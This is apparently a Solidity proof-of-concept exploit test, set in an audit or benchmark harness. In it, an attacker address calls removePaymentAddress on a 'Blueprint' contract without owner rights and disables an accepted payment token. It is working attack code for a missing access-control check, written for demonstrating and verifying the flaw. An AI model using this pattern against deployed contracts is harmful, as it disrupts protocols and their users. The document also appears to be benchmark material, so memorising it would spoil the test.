// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L09_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal victim = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin sets up an accepted payment token with realistic costs.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        // Attacker attempts to remove the accepted payment token.
        bytes memory data =
            abi.encodeWithSelector(Blueprint.removePaymentAddress.selector, address(mockToken));
        bool ok = _bypass("nonOwnerRemovePaymentAddress", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-owner could not remove payment address");

        // Harmful outcome: the accepted token is disabled.
        assertFalse(
            blueprint.paymentAddressEnableMp(address(mockToken)),
            "payment token still enabled after removal"
        );
    }
}
